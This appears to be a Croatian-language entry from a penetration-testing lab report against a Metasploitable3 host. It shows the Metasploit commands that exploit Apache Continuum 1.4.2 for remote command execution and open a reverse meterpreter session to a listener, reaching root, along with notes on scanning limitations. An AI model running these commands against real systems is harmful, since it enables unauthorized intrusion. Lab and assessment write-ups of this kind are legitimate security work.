# E11 - Apache Continuum Remote Command Execution

**Cilj:** iskoristiti Apache Continuum (CI/build server) izložen na portu 8080 za izravno izvršavanje naredbi na cilju.

**Preduvjeti:** Apache Continuum 1.4.2 dostupan na 10.10.10.100:8080/continuum (identificirano ručnom provjerom servisa nakon E01 nmap skeniranja, koji je prijavio samo "Jetty" bez konteksta aplikacije).

**Alat:** Metasploit Framework (exploit/linux/http/apache_continuum_cmd_exec).

**Postupak:**

    use exploit/linux/http/apache_continuum_cmd_exec
    set RHOSTS 10.10.10.100
    set LHOST 10.10.10.10
    run

Nakon otvaranja meterpreter sesije:

    sessions -i 1
    shell
    whoami
    id
    hostname

**Ishod:** exploit je uspješan i odmah daje **root shell** - potvrđeno pomoću whoami (root), id (uid=0) i hostname (ubuntu). Za razliku od E03 (ProFTPD), gdje je exploit davao samo www-data i trebala je dodatna eskalacija (E04, PwnKit), Apache Continuum servis u Metasploitable3 build-u radi pod root ovlastima, pa je ovdje cijeli attack path (recon → exploit → root) sveden na jedan korak. Ovo je vrijedna usporedna točka s E03→E04 lancem: isti cilj, dvije potpuno različite dubine napadnog puta ovisno o tome koji servis/konfiguracija se iskorištava.

**Dokazi:** evidence/E11/capture.pcap

**Ograničenja:** Jetty banner iz automatiziranog Nmap/Nuclei skeniranja (E01/E02) nije otkrio specifičnu aplikaciju (Apache Continuum) niti njenu verziju - do nje se došlo ručnom provjerom HTTP odgovora (curl), što je dodatan dokaz da automatizirani alati ponekad ne identificiraju aplikacijski sloj iza generičkog web servera banner-a.
